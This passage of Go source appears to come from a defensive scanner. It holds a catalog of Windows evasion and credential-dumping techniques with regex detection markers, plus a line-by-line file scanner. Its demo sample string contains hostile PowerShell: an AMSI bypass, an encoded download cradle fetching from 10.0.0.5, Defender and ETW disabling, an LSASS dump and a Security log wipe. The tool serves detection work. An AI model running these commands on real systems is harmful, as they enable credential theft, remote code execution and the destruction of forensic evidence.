		Tactic: "Defense Evasion", Technique: "T1055", Severity: "high",
		Summary:   "Process ghosting / herpaderping image-tamper techniques.",
		Detail:    "Create a file, map as image, delete/tamper before execution so scanners see the wrong content.",
		Commands:  []string{"NtCreateSection + delete + NtCreateProcessEx"},
		Markers:   []string{"herpaderp", "process.?ghost", "NtCreateProcessEx"},
		Detection: []string{"Kernel callbacks on section create", "File-to-image mismatches"},
		Refs:      []string{"MITRE T1055"},
		Tags:      []string{"ghosting", "herpaderping"},
	},
	{
		ID: "HOOK-IAT", Name: "IAT hooking", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1574.001", Severity: "medium",
		Summary:   "Import Address Table hooking for API interception.",
		Detail:    "Overwrite IAT entries to redirect API calls through attacker code.",
		Commands:  []string{"Patch IAT of LoadLibrary / CreateFile"},
		Markers:   []string{"IAT.?hook", "Import.?Address.?Table"},
		Detection: []string{"Integrity checks on IAT", "EDR inline hooks conflict"},
		Refs:      []string{"MITRE T1574.001"},
		Tags:      []string{"hook", "iat"},
	},
	{
		ID: "HOOK-INLINE", Name: "Inline API hooking", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1574.001", Severity: "medium",
		Summary:   "Inline (trampoline) hooks on API prologues.",
		Detail:    "Write JMP at function start; used both by EDRs and by malware to hide activity.",
		Commands:  []string{"Write JMP (0xE9) over API prologue"},
		Markers:   []string{"inline.?hook", "trampoline.?hook"},
		Detection: []string{"Detect prologue mutations", "Compare to disk image"},
		Refs:      []string{"MITRE T1574.001"},
		Tags:      []string{"hook", "inline"},
	},
	{
		ID: "LSA-PROTECT", Name: "LSASS / PPL awareness", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1003.001", Severity: "medium",
		Summary:   "Detect or bypass LSA protection / PPL.",
		Detail:    "Check RunAsPPL, attempt to open LSASS with PROCESS_VM_READ.",
		Commands:  []string{"reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa /v RunAsPPL"},
		Markers:   []string{"RunAsPPL", "lsass\\.exe.*PROCESS_VM_READ", "SeDebugPrivilege"},
		Detection: []string{"Enable RunAsPPL", "Alert on LSASS handle access"},
		Refs:      []string{"MITRE T1003.001"},
		Tags:      []string{"lsass", "ppl", "credential"},
	},
	{
		ID: "CRED-MIMIKATZ", Name: "Mimikatz / credential dump markers", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1003", Severity: "critical",
		Summary:   "Mimikatz and similar credential dumping tool markers.",
		Detail:    "sekurlsa::logonpasswords, privilege::debug, lsadump::sam strings.",
		Commands:  []string{"sekurlsa::logonpasswords", "privilege::debug"},
		Markers:   []string{"sekurlsa::", "privilege::debug", "lsadump::", "mimikatz"},
		Detection: []string{"Alert on mimikatz strings / behavior", "Enable Credential Guard"},
		Refs:      []string{"MITRE T1003"},
		Tags:      []string{"mimikatz", "credential"},
	},
	{
		ID: "CRED-PROCDUMP", Name: "ProcDump LSASS dump", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1003.001", Severity: "critical",
		Summary:   "Sysinternals ProcDump used against LSASS.",
		Detail:    "procdump -ma lsass.exe dumps LSASS memory for offline credential extraction.",
		Commands:  []string{"procdump -ma lsass.exe lsass.dmp"},
		Markers:   []string{"procdump.*lsass", "comsvcs\\.dll.*MiniDump", "MiniDumpWriteDump.*lsass"},
		Detection: []string{"Alert on LSASS MiniDump", "Block procdump vs lsass"},
		Refs:      []string{"MITRE T1003.001"},
		Tags:      []string{"procdump", "lsass"},
	},
	{
		ID: "WMI-PERSIST", Name: "WMI event subscription persistence", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1546.003", Severity: "high",
		Summary:   "WMI __EventFilter / CommandLineEventConsumer persistence.",
		Detail:    "Permanent WMI event subscriptions for fileless persistence.",
		Commands:  []string{"$filter = Set-WmiInstance ... __EventFilter; $consumer = ... CommandLineEventConsumer"},
		Markers:   []string{"__EventFilter", "CommandLineEventConsumer", "__FilterToConsumerBinding"},
		Detection: []string{"Audit WMI permanent subscriptions", "Autoruns WMI tab"},
		Refs:      []string{"MITRE T1546.003"},
		Tags:      []string{"wmi", "persistence"},
	},
	{
		ID: "SCHEDULED-TASK-HIDE", Name: "Hidden scheduled task", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1053.005", Severity: "medium",
		Summary:   "Create scheduled tasks with hidden/SDDL tricks.",
		Detail:    "Tasks with empty Author, SDDL denying read, or in non-standard folders.",
		Commands:  []string{"schtasks /create ... /ru SYSTEM", "Register-ScheduledTask with hidden"},
		Markers:   []string{"Register-ScheduledTask", "schtasks.*/create"},
		Detection: []string{"Enumerate all tasks including hidden", "Baseline task SDDL"},
		Refs:      []string{"MITRE T1053.005"},
		Tags:      []string{"schtask", "persistence"},
	},
	{
		ID: "TIMESTOMP", Name: "Timestomping", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1070.006", Severity: "low",
		Summary:   "Modify file timestamps to hide activity.",
		Detail:    "Set CreationTime/LastWriteTime to blend with legitimate files.",
		Commands:  []string{"(Get-Item f).CreationTime = ...", "timestomp"},
		Markers:   []string{"CreationTime\\s*=", "LastWriteTime\\s*=", "timestomp", "SetFileTime"},
		Detection: []string{"Compare $STANDARD_INFORMATION vs $FILE_NAME", "MFT analysis"},
		Refs:      []string{"MITRE T1070.006"},
		Tags:      []string{"timestomp", "anti-forensics"},
	},
	{
		ID: "CLEAR-LOGS", Name: "Clear Windows Event Logs", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1070.001", Severity: "high",
		Summary:   "wevtutil cl / Clear-EventLog to wipe evidence.",
		Detail:    "Clear Security/System/Application logs after an engagement (or by an attacker).",
		Commands:  []string{"wevtutil cl Security", "Clear-EventLog -LogName Security"},
		Markers:   []string{"wevtutil\\s+cl\\b", "Clear-EventLog", "EventLog.*Clear"},
		Detection: []string{"Alert on Security log clear (1102)", "Forward logs off-host"},
		Refs:      []string{"MITRE T1070.001"},
		Tags:      []string{"logs", "anti-forensics"},
	},
	{
		ID: "CLEAR-HISTORY", Name: "Clear PowerShell history", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1070.003", Severity: "low",
		Summary:   "Delete ConsoleHost_history.txt / Clear-History.",
		Detail:    "Removes interactive PowerShell command history.",
		Commands:  []string{"Remove-Item (Get-PSReadlineOption).HistorySavePath", "Clear-History"},
		Markers:   []string{"ConsoleHost_history", "Clear-History", "HistorySavePath"},
		Detection: []string{"Forward PS logs centrally", "File integrity on history path"},
		Refs:      []string{"MITRE T1070.003"},
		Tags:      []string{"history", "anti-forensics"},
	},
}

func catalogByID(id string) (CatalogEntry, bool) {
	for _, e := range catalog {
		if strings.EqualFold(e.ID, id) {
			return e, true
		}
	}
	return CatalogEntry{}, false
}

func categories() []string {
	seen := map[string]bool{}
	var out []string
	for _, e := range catalog {
		if e.Category != "" && !seen[e.Category] {
			seen[e.Category] = true
			out = append(out, e.Category)
		}
	}
	sort.Strings(out)
	return out
}

func platforms() []string {
	seen := map[string]bool{}
	var out []string
	for _, e := range catalog {
		if e.Platform != "" && !seen[e.Platform] {
			seen[e.Platform] = true
			out = append(out, e.Platform)
		}
	}
	sort.Strings(out)
	return out
}

func tactics() []string {
	seen := map[string]bool{}
	var out []string
	for _, e := range catalog {
		if e.Tactic != "" && !seen[e.Tactic] {
			seen[e.Tactic] = true
			out = append(out, e.Tactic)
		}
	}
	sort.Strings(out)
	return out
}

func searchCatalog(q string) []CatalogEntry {
	q = strings.ToLower(strings.TrimSpace(q))
	if q == "" {
		return nil
	}
	terms := strings.Fields(q)
	var out []CatalogEntry
	for _, e := range catalog {
		hay := strings.ToLower(strings.Join([]string{e.ID, e.Name, e.Category, e.Platform, e.Tactic, e.Technique, e.Summary, e.Detail, strings.Join(e.Commands, " "), strings.Join(e.Tags, " ")}, " "))
		all := true
		for _, t := range terms {
			if !strings.Contains(hay, t) {
				all = false
				break
			}
		}
		if all {
			out = append(out, e)
		}
	}
	return out
}

func filterByCategory(cat string) []CatalogEntry {
	var out []CatalogEntry
	for _, e := range catalog {
		if strings.EqualFold(e.Category, cat) {
			out = append(out, e)
		}
	}
	return out
}

func filterByPlatform(p string) []CatalogEntry {
	var out []CatalogEntry
	for _, e := range catalog {
		if strings.EqualFold(e.Platform, p) || strings.EqualFold(e.Platform, "any") || strings.EqualFold(e.Platform, "cross") {
			out = append(out, e)
		}
	}
	return out
}

type compiledMarker struct {
	entry CatalogEntry
	re    *regexp.Regexp
	raw   string
}

func buildMarkers() []compiledMarker {
	var out []compiledMarker
	for _, e := range catalog {
		for _, m := range e.Markers {
			re, err := regexp.Compile("(?i)" + m)
			if err != nil {
				re = nil
			}
			out = append(out, compiledMarker{entry: e, re: re, raw: m})
		}
	}
	return out
}

func scanReader(name string, r io.Reader) []detFinding {
	markers := buildMarkers()
	sc := bufio.NewScanner(r)
	sc.Buffer(make([]byte, 1024*1024), 8*1024*1024)
	var findings []detFinding
	seen := map[string]bool{}
	lineNo := 0
	for sc.Scan() {
		lineNo++
		text := sc.Text()
		low := strings.ToLower(text)
		for _, cm := range markers {
			hit := false
			if cm.re != nil {
				hit = cm.re.MatchString(text)
			} else {
				hit = strings.Contains(low, strings.ToLower(cm.raw))
			}
			if !hit {
				continue
			}
			key := cm.entry.ID + "#" + strconv.Itoa(lineNo)
			if seen[key] {
				continue
			}
			seen[key] = true
			ev := strings.TrimSpace(text)
			if len(ev) > 200 {
				ev = ev[:200] + "…"
			}
			findings = append(findings, detFinding{
				RuleID:    cm.entry.ID,
				Title:     cm.entry.Name,
				Severity:  cm.entry.Severity,
				Score:     detSevWeight[strings.ToLower(cm.entry.Severity)],
				Tactic:    cm.entry.Tactic,
				Technique: cm.entry.Technique,
				File:      name,
				Line:      lineNo,
				Evidence:  ev,
				Detail:    cm.entry.Summary,
				Detection: strings.Join(cm.entry.Detection, "; "),
				Refs:      cm.entry.Refs,
				Fprint:    fingerprint(cm.entry.ID, name, strconv.Itoa(lineNo)),
			})
		}
	}
	sortFindings(findings)
	return findings
}

func scanFile(path string) ([]detFinding, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return scanReader(filepath.Base(path), f), nil
}

func sortFindings(fs []detFinding) {
	sort.SliceStable(fs, func(i, j int) bool {
		ri, rj := detSevRank[strings.ToLower(fs[i].Severity)], detSevRank[strings.ToLower(fs[j].Severity)]
		if ri != rj {
			return ri > rj
		}
		if fs[i].File != fs[j].File {
			return fs[i].File < fs[j].File
		}
		return fs[i].Line < fs[j].Line
	})
}

func demoSample() string {
	return "# synthetic evasion script sample (authorized lab)\n$x = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\n$y = $x.GetField('amsiInitFailed','NonPublic,Static'); $y.SetValue($null,$true)\npowershell -w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMAAuADAALgA1AC8AYQAuAHAAcwAxACcAKQA=\nIEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/stage.ps1')\nAdd-MpPreference -ExclusionPath C:\\Users\\Public\nSet-MpPreference -DisableRealtimeMonitoring $true\n$env:COMPlus_ETWEnabled = '0'\nprocdump -ma lsass.exe C:\\temp\\lsass.dmp\nwevtutil cl Security\n"
}
